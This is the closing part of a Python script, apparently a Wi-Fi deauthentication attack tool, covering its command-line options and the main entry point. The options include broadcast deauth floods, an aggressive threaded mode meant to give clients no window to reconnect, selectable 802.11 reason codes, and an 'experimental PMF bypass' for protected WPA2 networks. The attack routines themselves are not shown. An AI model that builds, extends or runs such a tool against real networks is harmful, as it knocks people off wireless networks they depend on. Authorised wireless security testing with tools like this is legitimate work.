    parser.add_argument("-n", "--count",        type=int, default=5,
                        help="Deauth frames per burst per direction (default: 5)")
    parser.add_argument("-s", "--sleep",        type=float, default=5.0,
                        help="Seconds between client sweeps (default: 5)")
    # configurable scan window
    parser.add_argument("--scan-duration",      type=float, default=8.0,
                        help="Seconds airodump-ng listens per sweep (default: 8)")
    # per-client delay in aggressive mode
    parser.add_argument("--delay",              type=float, default=0.1,
                        help="Seconds between clients in aggressive deauth loop (default: 0.1)")
    parser.add_argument("--broadcast",          action="store_true",
                        help="Also blast ff:ff:ff:ff:ff:ff deauth")
    parser.add_argument("--aireplay",           action="store_true",
                        help="Use aireplay-ng instead of Scapy for deauth")
    parser.add_argument("--aggressive",         action="store_true",
                        help="Threaded mode: deauth runs in parallel with scanning "
                             "so clients get no reconnect window")
    parser.add_argument("--scan-only",          action="store_true",
                        help="Passive mode — discover and log clients, no deauth")
    parser.add_argument("--auto-monitor",       action="store_true",
                        help="Auto enable monitor mode via airmon-ng (pass base iface e.g. wlan0)")
    # mesh / multi-AP SSID handling
    parser.add_argument("--auto-bssid",         action="store_true",
                        help="Auto-select strongest AP when SSID spans multiple BSSIDs (mesh/roaming)")
    # deauth reason code
    parser.add_argument("--reason",             type=int, default=7,
                        help="802.11 deauth reason code (default: 7 = class-3-frame). "
                             "Common: 1=unspecified, 4=inactivity, 7=class3-frame")
    parser.add_argument("--log",                default=None, metavar="FILE",
                        help="Save a timestamped kick log to a file (appends across sessions)")
    parser.add_argument("--live-table",         action="store_true",
                        help="Show a live client table instead of scrolling log (clears screen every 2 s)")
    parser.add_argument("--no-bypass", "-nb",   action="store_true",
                        help="Disable experimental PMF bypass (use normal deauths even on WPA2+PMF)")

    args = parser.parse_args()

    # check for updates in the background, never blocks
    threading.Thread(target=_check_update, daemon=True).start()

    KTO(
        interface     = args.interface,
        ssid          = args.target,
        whitelist     = load_whitelist(args.whitelist, args.whitelist_file),
        channel       = args.channel,
        deauth_count  = args.count,
        interval      = args.sleep,
        scan_duration = args.scan_duration,
        deauth_delay  = args.delay,
        broadcast     = args.broadcast,
        use_aireplay  = args.aireplay,
        aggressive    = args.aggressive,
        scan_only     = args.scan_only,
        auto_monitor  = args.auto_monitor,
        auto_bssid    = args.auto_bssid,
        reason        = args.reason,
        log_file      = args.log,
        live_table    = args.live_table,
        no_bypass     = args.no_bypass,
    ).run()


if __name__ == "__main__":
    main()
